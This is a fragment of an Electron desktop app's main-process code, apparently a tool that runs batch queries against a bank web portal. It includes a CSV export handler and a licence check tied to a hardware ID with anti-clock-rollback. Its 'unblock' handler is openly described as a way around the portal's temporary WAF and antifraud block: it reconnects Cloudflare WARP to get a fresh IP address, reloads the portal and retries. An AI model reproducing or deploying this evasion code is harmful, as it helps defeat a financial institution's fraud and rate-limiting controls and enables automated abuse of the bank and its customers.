  const gEF = licGate(); if (gEF) return gEF;
  try {
    const p = payload || {};
    const defaultName = String(p.defaultName || 'consulta_bbog.csv');
    const filters = Array.isArray(p.filters) && p.filters.length ? p.filters : [{ name: 'Todos', extensions: ['*'] }];
    const content = String(p.content == null ? '' : p.content);

    // Guardado directo (sin dialogo) si la UI lo pide como respaldo.
    if (p.direct) {
      const destino = path.join(exportDir(), defaultName);
      return guardarSeguro(destino, content, defaultName);
    }

    // Intento 1: dialogo.
    let destino = null;
    try {
      const res = await dialog.showSaveDialog(uiWin && !uiWin.isDestroyed() ? uiWin : undefined, {
        title: 'Guardar exportacion',
        defaultPath: path.join(exportDir(), defaultName),
        filters,
      });
      if (res && res.canceled) return { ok: false, canceled: true };
      if (res && res.filePath) destino = res.filePath;
    } catch (dlgErr) {
      // El dialogo fallo (sin permisos o entorno restringido): cae a guardado directo.
      console.error('[export] dialogo fallo, guardando directo:', dlgErr && dlgErr.message);
    }

    // Si no hubo destino elegido, guardar directo.
    if (!destino) destino = path.join(exportDir(), defaultName);
    const out = guardarSeguro(destino, content, defaultName);
    if (out.ok) return { ...out, viaDialog: !!p.__usedDialog };
    return out;
  } catch (err) {
    return { ok: false, error: String((err && err.message) || err) };
  }
});

app.whenReady().then(() => {
  // Si quedó un lote a medias (cierre/crash), no permitir saltarse el enfriamiento.
  try { if (pendingBatch() && !cooldownInfo().active) startCooldown(); } catch (e) {}
  clearBatchMark();
  createWindows();
});

// ============================================================================
// SISTEMA DE LICENCIAS + IDENTIDAD DE EQUIPO
// ============================================================================
const LICENSE_FILE = path.join(app.getPath('userData'), 'licencia.key');
function readLicenseFile() {
  try { if (fs.existsSync(LICENSE_FILE)) return fs.readFileSync(LICENSE_FILE, 'utf8').trim(); } catch (e) {}
  return null;
}
function _baseLicStatus() {
  const txt = readLicenseFile();
  if (!txt) return { activa: false, motivo: 'sin_licencia', hwid: lic.computeHWID() };
  const v = lic.verifyLicense(txt);
  let rest = v.restanteMs != null ? v.restanteMs : null;
  if (rest != null && rest < 0) rest = 0; // cosmetica: nunca negativo
  return { activa: v.ok, motivo: v.motivo, hwid: lic.computeHWID(), datos: v.datos || null, restanteMs: rest };
}
// Gate central: licencia + anti-retroceso de reloj. TODOS los IPC que tocan la
// red pasan por aqui (no solo el lote). Devuelve null si pasa; si no, el objeto
// de error { ok:false, code, error } listo para retornar al renderer.
function licGate() {
  const st = _baseLicStatus();
  if (!st.activa) return { ok: false, code: 'LICENCIA', error: 'LICENCIA_INVALIDA:' + (st.motivo || '') };
  try {
    // anti-retroceso: actualiza el maximo visto y avisa si el reloj se fue al futuro
    const r = lic.antiClockRollback(app.getPath('userData'));
    if (r && r.sospecha) {
      if (lic.clockBeforeIssue((st.datos && st.datos.emitida) || '')) return { ok: false, code: 'RELOJ', error: 'RELOJ_ALTERADO' };
    }
    const ahead = lic.clockAheadOfSeen(app.getPath('userData'));
    if (ahead && ahead.ahead) return { ok: false, code: 'RELOJ', error: 'RELOJ_ALTERADO' };
  } catch (e) { return { ok: false, code: 'RELOJ', error: 'RELOJ_ALTERADO' }; }
  return null;
}
function currentLicStatus() { return _baseLicStatus(); }

ipcMain.handle('lic-hwid', () => lic.computeHWID());
ipcMain.handle('lic-status', () => currentLicStatus());
ipcMain.handle('lic-activate', async (e, text) => {
  try {
    const v = lic.verifyLicense(text);
    if (!v.ok) return { ok: false, motivo: v.motivo };
    fs.writeFileSync(LICENSE_FILE, String(text).trim());
    return { ok: true, datos: v.datos, restanteMs: v.restanteMs };
  } catch (err) { return { ok: false, motivo: 'error:' + err.message }; }
});
ipcMain.handle('lic-check', () => currentLicStatus());

// ---- BLOQUEO/DESBLOQUEO (WAF temporal + antifraude) -------------------------
// El usuario reporto "Bloqueo temporal del servidor". Estrategia del boton:
//  1) reconectar WARP (IP nueva)  2) refrescar portal  3) reintentar.
const WARP_CLI = 'C:\\Program Files\\Cloudflare\\Cloudflare WARP\\warp-cli.exe';
function runWarp(args) {
  return new Promise((resolve) => {
    try {
      const p = spawn(WARP_CLI, args, { windowsHide: true });
      let o = ''; p.stdout.on('data', d => o += d); p.stderr.on('data', d => o += d);
      p.on('close', () => resolve(o.trim())); p.on('error', (err) => resolve('ERR:' + err.message));
    } catch (err) { resolve('ERR:' + err.message); }
  });
}
ipcMain.handle('unblock', async () => {
  const log = [];
  // 1) estado WARP
  const st0 = await runWarp(['status']); log.push('WARP status: ' + st0);
  // 2) desconectar y reconectar para obtener IP nueva
  await runWarp(['disconnect']);
  await new Promise(r => setTimeout(r, 1500));
  const c = await runWarp(['connect']); log.push('WARP connect: ' + c);
  await new Promise(r => setTimeout(r, 3000));
  const st1 = await runWarp(['status']); log.push('WARP status: ' + st1);
  // 3) refrescar portal
  if (bankWin) { ready = false; lastError = null; bankWin.webContents.reload(); }
  log.push('Portal refrescado. Esperando carga...');
  await new Promise(r => setTimeout(r, 4000));
  try { await waitSpa(30000); } catch (e) {}
  return { ok: true, log: log.join('\n'), ready };
});
ipcMain.handle('warp-status', async () => runWarp(['status']));
app.on('before-quit', () => { quitting = true; });
app.on('window-all-closed', () => { if (process.platform !== 'darwin') app.quit(); });
